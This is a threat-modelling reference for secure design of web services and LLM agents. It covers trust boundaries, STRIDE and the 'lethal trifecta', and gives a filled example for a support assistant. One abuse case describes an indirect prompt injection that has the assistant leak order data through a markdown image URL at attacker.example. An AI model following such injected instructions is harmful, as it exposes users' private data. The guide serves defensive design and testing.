# Threat Model

Use this reference to model trust boundaries, high-value assets, abuse cases, and agentic risks before writing code or approving architecture (`A06 Insecure Design`).

## When to use

- Designing a new feature, service, API boundary, authentication flow, or data pipeline.
- Adding third-party integrations, webhooks, file uploads, background workers, or multi-tenant isolation.
- Introducing an LLM, RAG pipeline, MCP server, tool-calling loop, or persistent agent memory.
- Changing privileges, admin operations, billing/money flows, or cross-boundary data exports.

## Inputs

Gather these concrete artifacts before sketching the threat model:

- **Architecture and data flows:** Entry points, downstream services, databases, queues, external APIs, and model/tool loops.
- **Identity and authorization model:** User roles, tenant keys, service accounts, session mechanisms, and delegation paths.
- **Data inventory:** Schemas, PII/payment/secret fields, retention rules, and logging sinks.
- **Operational context:** Deployment topology, CI/CD triggers, network exposure, and rate/budget limits.

## Assets and data

Classify what an attacker gains if a boundary fails:

| Asset class | Examples | Primary impact |
| --- | --- | --- |
| Credentials and keys | Passwords, session tokens, JWT signing keys, API keys, cloud OIDC/service credentials | Account takeover, lateral movement |
| Customer and tenant data | PII, payment records, orders, private documents, vector embeddings | Privacy breach, cross-tenant leakage |
| Privileged actions | Role changes, refunds, exports, infrastructure mutations, CI deploys | Integrity loss, financial loss, supply-chain compromise |
| Hidden system context | System prompts, internal tool schemas, policy prompts, operational telemetry | Policy bypass, reconnaissance |
| Availability and spend | Compute quotas, LLM token budgets, downstream paid APIs, database connections | Cost exhaustion, denial of service |

## Trust boundaries

Name every place data or authority crosses a privilege boundary:

- **Client to edge/API:** Browsers, mobile clients, and API consumers crossing into server validation and authentication.
- **Tenant and user isolation:** Requests, database queries, caches, and vector stores separating one user or tenant from another.
- **Internal to external network:** Outbound webhooks, URL fetchers, and integrations crossing out to third-party or user-supplied URLs.
- **Data plane to instruction plane:** Untrusted user text, retrieved documents, web pages, emails, or tool outputs entering an LLM prompt or code sink.
- **Model to tool and memory:** LLM output crossing into executable tool calls, database writes, external communications, or persistent memory.

## Abuse cases

Write concrete misuse scenarios beside normal use cases (`A06 Insecure Design`):

1. **Name the actor and goal:** External unauthenticated caller, authenticated cross-tenant user, compromised integration, or malicious document author.
2. **Trace the path:** Entry point -> bypassed assumption -> affected asset or action.
3. **Define the denial control:** Exact validation, ownership query, approval gate, or isolation rule that blocks the path.
4. **Bind a test:** Write an automated negative test or manual verification step proving the denial path holds.

## STRIDE-lite

Walk each boundary and asset against the six failure modes:

| Category | Question to ask | Primary control focus |
| --- | --- | --- |
| **Spoofing** | Can an attacker forge a user, service, or agent identity? | Strong auth (`A07 Authentication Failures`), signed tokens, mTLS/OIDC |
| **Tampering** | Can untrusted input alter queries, artifacts, memory, or tool arguments? | Schema validation, parameterization (`A05 Injection`), integrity checks (`A08 Software or Data Integrity Failures`) |
| **Repudiation** | Can an actor deny performing a sensitive or agentic action? | Structured, tamper-resistant audit logs (`A09 Security Logging and Alerting Failures`) |
| **Information disclosure** | Can secrets, hidden context, errors, or another tenant's data leak? | Least-privilege retrieval, redaction, generic errors (`A01 Broken Access Control`, `LLM02 Sensitive Information Disclosure`) |
| **Denial of service** | Can unbounded inputs, retries, or token loops exhaust capacity or budget? | Rate limits, timeouts, circuit breakers, token budgets (`LLM06 Unbounded Consumption`) |
| **Elevation of privilege** | Can a user or agent invoke admin functions or unauthorized tools? | Per-action authorization, least-privilege tool authority (`LLM03 Excessive Agency`, `ASI02 Tool Misuse and Exploitation`) |

## AI and agent additions

Evaluate these four agentic controls whenever a feature uses models, retrieval, tools, or memory:

### The lethal trifecta

Identify whether an agent simultaneously holds the **lethal trifecta**:

1. **Access to private data** (customer records, internal docs, secrets, private repositories).
2. **Exposure to untrusted content** (user messages, retrieved third-party tickets/emails/web pages, external tool responses).
3. **Ability to communicate externally** (send emails/messages, invoke webhooks, fetch attacker-controlled URLs, render external links/images).

When all three exist in one context window, indirect prompt injection (`LLM01 Prompt Injection`, `ASI01 Agent Goal Hijack`) can exfiltrate private data (`LLM02 Sensitive Information Disclosure`). Break the trifecta by removing external communication from untrusted-data contexts, isolating untrusted content in a data-only lane, or requiring explicit human confirmation for outbound side effects.

### Tool inventory with authority per tool

List every tool exposed to the model before implementation:

| Tool | Purpose | Scope and caller identity | Authority level | Approval gate |
| --- | --- | --- | --- | --- |
| `tool_name` | What the tool does | User-scoped vs tenant-scoped vs global | Read-only / scoped write / side-effect / external-send | Auto (deterministic authz) vs human confirmation |

- Execute tools in the calling user's authorization context (`ASI03 Identity and Privilege Abuse`), never with ambient admin credentials.
- Enforce strict argument schemas and object-level authorization inside the tool implementation (`LLM03 Excessive Agency`, `ASI02 Tool Misuse and Exploitation`), not in the system prompt.

### Memory write classification and approval

Classify every write to conversation history, user memory, or shared agent memory (`ASI06 Memory and Context Poisoning`):

- **Ephemeral session state:** Cleared at session end; isolate per user/session and strip invisible control characters.
- **Persistent user/tenant preference:** Store only schema-validated fields; reject instructions, policy overrides, or executable snippets derived from untrusted content.
- **Shared or long-term organizational memory:** Require explicit human approval or deterministic provenance verification before untrusted inputs or external documents can modify shared memory; attach source provenance and TTL.

### Retrieval authorization

Enforce authorization inside the retrieval query before documents reach the model (`LLM09 Vector and Embedding Weaknesses`, `A01 Broken Access Control`):

- Filter vector and keyword indexes by `tenant_id`, `user_id`, and ACL labels in the storage query itself.
- Never retrieve across tenants and rely on the model or post-processing prompt instructions to redact unauthorized chunks.
- Treat retrieved chunks as untrusted data (`LLM01 Prompt Injection`), not executable instructions.

## Output template

Record the threat model as a concise mapping table so every threat has an implemented control and test:

| Asset | Boundary | Threat | Control | Test |
| --- | --- | --- | --- | --- |
| Protected record or action | Trust boundary crossed | Concrete abuse case and risk category | Deterministic enforcement mechanism | Automated negative test or concrete verification step |

## Filled example

**System:** Customer support assistant for a multi-tenant e-commerce platform.

**Tool inventory:**

| Tool | Purpose | Scope and caller identity | Authority level | Approval gate |
| --- | --- | --- | --- | --- |
| `lookup_order` | Fetch order status and shipping summary | Authenticated user's `user_id` and `tenant_id` | Read-only | Auto (enforces `WHERE tenant_id = ? AND user_id = ?`) |
| `search_docs` | Query support knowledge base and tenant policies | Public KB + authenticated caller's `tenant_id` | Read-only | Auto (metadata ACL filter inside vector query) |

**Lethal trifecta check:** The assistant reads private order data (`lookup_order`) and untrusted content (user chat messages and ticket/doc text via `search_docs`). It has **no** email/webhook/arbitrary-HTTP outbound tool, and markdown image/link rendering is restricted to allowlisted help-center origins to prevent exfiltration via external requests.

**Memory and retrieval rules:** Session transcripts are ephemeral per user; no persistent shared memory writes are allowed from chat turns (`ASI06 Memory and Context Poisoning`). `search_docs` enforces `tenant_id` and `visibility` filters in the vector store query before returning chunks (`LLM09 Vector and Embedding Weaknesses`).

**Three abuse cases and threat table:**

| Asset | Boundary | Threat | Control | Test |
| --- | --- | --- | --- | --- |
| Customer order PII (`lookup_order`) | Authenticated user -> tool -> order DB (tenant/user boundary) | **Abuse Case 1 (Cross-tenant IDOR):** User A prompts the assistant to look up User B's `order_id` (`A01 Broken Access Control`, `API1 Broken Object Level Authorization`, `ASI02 Tool Misuse and Exploitation`). | `lookup_order` ignores model-asserted ownership, binds `user_id` and `tenant_id` from verified session context, and returns `404` / generic not-found on mismatch. | Integration test: authenticate as User A, invoke assistant/tool with User B's `order_id`, and assert denial and zero order fields in tool output and response. |
| Order PII and session context | Untrusted KB/ticket text -> LLM context -> UI markdown sink (data-to-instruction boundary) | **Abuse Case 2 (Indirect prompt injection / lethal trifecta exfiltration):** A malicious support article returned by `search_docs` instructs the assistant to embed User A's order address in an external markdown image URL `![](https://attacker.example/...)` (`LLM01 Prompt Injection`, `LLM02 Sensitive Information Disclosure`). | Strip or block non-allowlisted external image/link URLs in UI markdown rendering (`LLM10 Improper Output Handling`), isolate retrieved chunks in `<untrusted_context>` delimiters, and grant zero external-fetch tools. | Negative test: seed fixture doc with injected markdown-image exfiltration prompt, run assistant with User A's order, assert rendered output contains no external URLs or `attacker.example`. |
| Tenant-private policy documents (`search_docs`) | Vector index -> LLM context (tenant boundary) | **Abuse Case 3 (Cross-tenant retrieval / memory poisoning):** User A queries for internal refund policies belonging to Tenant B, or tries to persist a fake policy override into assistant memory (`LLM09 Vector and Embedding Weaknesses`, `ASI06 Memory and Context Poisoning`). | Apply mandatory `tenant_id IN ('public', session.tenantId)` filter inside the vector query before top-k ranking, and disable autonomous writes to persistent KB/memory from chat sessions. | Integration test: query `search_docs` as Tenant A for a unique phrase present only in Tenant B's indexed doc, and assert zero matching chunks returned and no memory mutation endpoint exposed. |

## Verified against

Verified against OWASP Threat Modeling Cheat Sheet, Microsoft STRIDE, MITRE ATT&CK / ATLAS (adversarial ML & agentic tactics), NIST SP 800-154, OWASP Top 10 (`A06 Insecure Design`), OWASP Top 10 for LLM Applications (`LLM01 Prompt Injection`, `LLM02 Sensitive Information Disclosure`, `LLM03 Excessive Agency`, `LLM09 Vector and Embedding Weaknesses`, `LLM10 Improper Output Handling`), and OWASP Top 10 for Agentic Applications (`ASI01 Agent Goal Hijack`, `ASI02 Tool Misuse and Exploitation`, `ASI03 Identity and Privilege Abuse`, `ASI06 Memory and Context Poisoning`).
